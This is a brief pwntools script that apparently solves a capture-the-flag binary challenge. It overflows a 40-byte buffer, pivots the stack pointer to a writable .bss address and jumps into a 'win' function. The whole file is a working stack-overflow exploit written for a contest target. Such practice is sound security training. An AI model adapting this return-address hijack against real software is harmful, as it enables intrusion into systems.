#!/usr/bin/env python3

from pwn import *

BINARY = './dist/chall'
HOST = 'chall.agrihack.my.id'
PORT = 31606

elf = context.binary = ELF(BINARY)

# p = connect(HOST, PORT)
p = process(BINARY)

pop_rbp_ret = 0x40118d
bss_writable = 0x404020 + 0x98
win_skipped = 0x4011d2

payload = flat([
    b'A'*40,
    pop_rbp_ret,
    bss_writable,
    win_skipped
 ])

p.sendline(payload)

p.interactive()
